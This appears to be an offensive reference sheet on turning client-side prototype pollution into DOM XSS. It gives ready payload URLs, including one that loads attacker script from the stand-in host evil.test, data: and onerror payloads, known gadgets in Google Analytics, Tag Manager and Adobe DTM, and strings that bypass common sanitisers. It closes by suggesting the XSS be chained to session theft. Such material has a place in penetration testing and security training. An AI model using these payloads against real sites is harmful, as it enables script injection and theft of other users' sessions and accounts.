# Client-side prototype pollution (CSPP) gadgets and DOM XSS

Once you have a CSPP source (prototype confirmed polluted in the console), you need a gadget: an
undefined property the page or a library reads and passes to a DOM XSS sink. Find gadgets with DOM
Invader, with the `debugger`/`defineProperty` trace method, or by reaching for the known library
gadgets below.

## Finding a gadget manually
With the script paused at a `debugger` statement (Burp response interception), run in the console:
```
Object.defineProperty(Object.prototype, 'GADGET_CANDIDATE', {
  get() { console.trace(); return 'polluted'; }
});
```
Continue execution. A stack trace means the property is read; follow it and step through to see whether
it reaches `innerHTML`, `eval`, `script.src`, `setTimeout`, `document.write`, `$.html()`, etc.

## Application / config gadgets
- **script.src import** - a config value used to build a script URL:
  `let script=document.createElement('script'); script.src=`${config.transport_url}/x.js`;`
  Pollute `?__proto__[transport_url]=//evil.test` to import attacker JS, or embed XSS directly with a
  data: URL and comment out the suffix: `?__proto__[transport_url]=data:,alert(1);//`.
- **innerHTML** - a config/data value written to `innerHTML`. For an element that already has children,
  prefer a payload that fires without re-parsing (`<img src onerror=alert(1)>`) over `<script>` (which
  does not execute via innerHTML).

## Browser-API gadgets
- **fetch()** - the options object's undefined properties are inherited. Pollute `headers`:
  `?__proto__[headers][x-username]=<img/src/onerror=alert(1)>`; if the server reflects that header into
  JSON the client writes to `innerHTML`, you get DOM XSS. You can also inject a `body`.
- **Object.defineProperty()** - the descriptor is an object. If the developer omits `value` (defining a
  property only to "lock" it), pollute `Object.prototype.value` and the property is set to your value
  despite `writable:false`. Polluting `configurable` makes a "locked" property redefinable later (a
  path to a JS sandbox escape).
- **localStorage / sessionStorage** inherit from Object.prototype. If code reads `localStorage.foo`
  (property access) rather than `localStorage.getItem('foo')`, pollute `Object.prototype.foo`.

## Widespread library / analytics gadgets (nearly every site ships one)
You often need no app-specific gadget; the tag/analytics scripts are the gadget:
- **Google Analytics** - gadget `hitCallback` reaches a `setTimeout` sink -> runs your string as code.
- **Google Tag Manager** - gadget `sequence` reaches an `eval` sink; `event_callback` reaches
  `setTimeout`. Real PoC shape: `.../?__proto__[sequence]=alert(document.domain)-` (the trailing `-`
  keeps the value valid in the surrounding JS expression).
- **Adobe Dynamic Tag Management** - `cspNonce` and `bodyHiddenStyle` reach `innerHTML`;
  `trackingServerSecure` reaches `script.src` (you control the host). Catalogued in Sergey Bobrov's
  BlackFan/client-side-prototype-pollution repo (keep it as a gadget reference).

## Other pollution tricks
- **Array index pollution**: `a.constructor.prototype[1]="payload"` makes `someArray[1]` return
  `"payload"` for any array lacking its own index 1 (you cannot overwrite existing values; target
  used-but-unset indexes).
- **HTML element pollution**: overwrite a created element's rendered HTML via
  `settings[root][ownerDocument][body][innerHTML]="<svg onload=alert(document.domain)>"` (polluting
  `ownerDocument.body.innerHTML` survives a later direct innerHTML write).

## Defenses this bypasses
- `__proto__`-only key filters -> use `constructor.prototype`.
- Single (non-recursive) strip -> `__pro__proto__to__`.
- `Object.defineProperty` "locking" without a `value` -> pollute `value`.
- These are why a site that "handles prototype pollution" can still be exploitable; test the defense,
  do not trust it.

## Impact framing
CSPP from a URL is a single crafted link: anyone who opens it runs the gadget's sink in their session,
with no further interaction. Chain the DOM XSS to session theft / account actions as per the `xss`
skill. The pollution itself clears on page refresh (client-side), so it is per-victim-visit, not stored
(unless the source value is itself persisted by the app).
